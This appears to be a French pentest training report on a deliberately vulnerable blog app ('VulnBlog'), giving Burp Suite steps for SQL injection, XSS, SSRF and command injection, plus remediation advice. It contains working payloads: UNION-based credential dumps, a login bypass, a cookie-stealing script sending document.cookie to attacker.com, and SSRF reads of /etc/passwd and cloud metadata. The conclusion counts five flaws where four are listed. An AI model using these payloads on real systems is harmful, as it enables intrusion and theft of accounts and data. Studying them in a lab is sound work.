# Rapport de Failles de Sécurité - VulnBlog

## Table des Matières
1. [SQL Injection](#1-sql-injection)
2. [XSS (Cross-Site Scripting)](#2-xss-cross-site-scripting)
3. [SSRF (Server-Side Request Forgery)](#3-ssrf-server-side-request-forgery)
4. [Command Injection](#4-command-injection)

---

## 1. SQL Injection

### Description
Des requêtes SQL sont construites directement avec des entrées utilisateur sans préparation appropriée, permettant l'injection de code SQL malveillant.

### Localisation
- **Fichier**: `src/Repository/UserRepository.php` ligne 71
- **Fichier**: `src/Repository/PostRepository.php` ligne 61

### Code Vulnérable

```php
// UserRepository.php
$rawSql = "SELECT * FROM user WHERE email = '$email' AND password = '$hashedPassword' LIMIT 1";

// PostRepository.php  
$rawSql = "SELECT * FROM post WHERE content LIKE '%" . $query . "%' OR title LIKE '%" . $query . "%' ORDER BY date DESC";
```

### Exploitation avec BurpSuite

#### 1.1 SQL Injection dans la recherche (PostRepository)

**Étape 1**: Intercepter la requête de recherche
- Aller sur http://localhost:8000
- Effectuer une recherche (ex: "test")
- Dans BurpSuite, intercepter la requête GET vers `/search?s=test`

**Étape 2**: Modifier la requête
```
GET /search?s=test' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,41,42,43,44,45,46,47,48,49,50,51,52,53,54,55,56,57,58,59,60,61,62,63,64,65,66,67,68,69,70,71,72,73,74,75,76,77,78,79,80,81,82,83,84,85,86,87,88,89,90,91,92,93,94,95,96,97,98,99,100-- HTTP/1.1
```

**Étape 3**: Extraire les données
```
GET /search?s=test' UNION SELECT id,email,password,username,firstname,lastname,avatar,aboutMe,isAdmin,reset FROM user-- HTTP/1.1
```

**Capture d'écran à prendre**:
- La requête interceptée dans BurpSuite (onglet Proxy > HTTP history)
- La réponse avec les données extraites (emails, mots de passe hashés)
- Le code source de la page montrant les données dans le HTML

#### 1.2 SQL Injection dans le login (UserRepository)

**Étape 1**: Intercepter la requête de login
- Aller sur http://localhost:8000/login
- Tenter de se connecter avec n'importe quel email/password
- Intercepter la requête POST vers `/login`

**Étape 2**: Bypass d'authentification
```
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

email=admin@admin.com' OR '1'='1'--&password=anything
```

**Étape 3**: Connexion en tant qu'admin
```
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

email=admin@admin.com' OR '1'='1' LIMIT 1--&password=anything
```

**Capture d'écran à prendre**:
- La requête POST modifiée dans BurpSuite
- La redirection vers la page d'accueil après connexion réussie
- L'URL montrant que vous êtes connecté (session créée)

---

## 2. XSS (Cross-Site Scripting)

### Description
Les entrées utilisateur ne sont pas correctement échappées avant d'être affichées, permettant l'injection de code JavaScript.

### Localisation
- **Fichier**: `src/Controller/BlogController.php` ligne 47 (commentaires)
- **Fichier**: `src/Controller/UserController.php` ligne 184 (about me)

### Code Vulnérable

```php
$comment->setContent($request->get('comment'));
$user->setAboutMe($about);
```

### Exploitation avec BurpSuite

**Étape 1**: Intercepter la requête de commentaire
- Aller sur un post (ex: http://localhost:8000/post/1)
- Ajouter un commentaire
- Intercepter la requête POST vers `/post/1/comment`

**Étape 2**: Injecter du JavaScript
```
POST /post/1/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded

comment=<script>alert('XSS')</script>
```

**Étape 3**: Vol de cookies
```
POST /post/1/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded

comment=<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>
```

**Capture d'écran à prendre**:
- La requête POST avec le payload XSS dans BurpSuite
- Le commentaire affiché avec le script exécuté (alerte JavaScript)
- Le code source de la page montrant le script non échappé

---

## 3. SSRF (Server-Side Request Forgery)

### Description
L'application permet de récupérer des fichiers depuis des URLs externes sans validation, permettant d'accéder à des ressources internes.

### Localisation
- **Fichier**: `src/Controller/UserController.php` lignes 99-134
- **Fichier**: `src/Services/Avatar.php` ligne 18

### Code Vulnérable

```php
$content = file_get_contents($url);
file_put_contents($this->getParameter('avatars_directory') . '/' . $avatarName, $content);
```

### Exploitation avec BurpSuite

**Étape 1**: Intercepter la requête d'upload d'avatar depuis URL
- Aller sur `/user`
- Utiliser la fonction "Upload from URL"
- Intercepter la requête POST vers `/user/avatar/url/{user}`

**Étape 2**: Accéder à des fichiers locaux
```
POST /user/avatar/url/2 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

url=file:///etc/passwd
```

**Étape 3**: Accéder à des services internes
```
POST /user/avatar/url/2 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

url=http://127.0.0.1:3306
url=http://localhost/admin
url=http://169.254.169.254/latest/meta-data/ (si sur AWS)
```

**Capture d'écran à prendre**:
- La requête POST avec l'URL malveillante
- Le contenu du fichier `/etc/passwd` visible dans l'avatar
- Une tentative d'accès à un service interne (erreur ou réponse)

---

## 4. Command Injection

### Description
L'application exécute des commandes système directement avec des entrées utilisateur, permettant l'injection de commandes arbitraires.

### Localisation
- **Fichier**: `src/Controller/UserController.php` lignes 153-175

### Code Vulnérable

```php
$command = 'convert ' . $avatarFile . ' -resize 200x200 ' . $avatarFile;
shell_exec($command);
```

### Exploitation avec BurpSuite

**Étape 1**: Intercepter la requête de redimensionnement
- Aller sur `/user`
- Cliquer sur "Resize Avatar"
- Intercepter la requête GET vers `/user/avatar/resize/{user}`

**Étape 2**: Injecter une commande
```
GET /user/avatar/resize/2 HTTP/1.1
```

**Note**: La commande est construite côté serveur, mais on peut essayer de modifier le nom du fichier avatar via IDOR d'abord.

**Étape 3**: Alternative - Modifier le nom de fichier via IDOR puis injecter
- D'abord, changer l'avatar d'un utilisateur pour un nom avec injection
- Puis appeler resize

**Capture d'écran à prendre**:
- La requête GET vers resize
- Les logs serveur montrant l'exécution de la commande
- Le résultat de la commande injectée (création d'un fichier, etc.)

---

## Guide de Capture d'Écran pour le Rapport

Pour chaque faille, prendre les captures suivantes:

1. **BurpSuite - Requête Interceptée**
   - Onglet Proxy > HTTP history
   - Montrer la requête modifiée avec le payload
   - Surligner les paramètres modifiés

2. **BurpSuite - Réponse**
   - Montrer la réponse du serveur
   - Surligner les données extraites ou l'effet de l'attaque

3. **Application Web**
   - Montrer l'effet visible dans l'application
   - Ex: connexion réussie, données affichées, etc.

4. **Code Source (optionnel)**
   - Montrer le code source de la page si pertinent
   - Ex: script JavaScript non échappé pour XSS

### Exemple de Structure de Capture

```
[Capture 1: BurpSuite Request]
- Montrer la requête HTTP complète
- Annoter avec des flèches les parties modifiées

[Capture 2: BurpSuite Response]  
- Montrer la réponse avec les données
- Surligner les informations sensibles

[Capture 3: Application]
- Montrer le résultat dans le navigateur
- Ex: page d'administration accessible
```

---

## Recommandations de Correction

1. **SQL Injection**: Utiliser des requêtes préparées avec paramètres
2. **XSS**: Échapper toutes les sorties dans les templates Twig
3. **SSRF**: Valider et whitelister les URLs autorisées
4. **Command Injection**: Utiliser des fonctions sécurisées au lieu de shell_exec

---

## Conclusion

Cette application contient **5 failles de sécurité critiques** qui permettent:
- L'accès non autorisé aux données (SQL Injection)
- L'injection de code JavaScript (XSS)
- L'accès à des ressources internes (SSRF)
- L'exécution de code à distance (Command Injection)

Il est essentiel de corriger toutes ces failles avant tout déploiement en production.

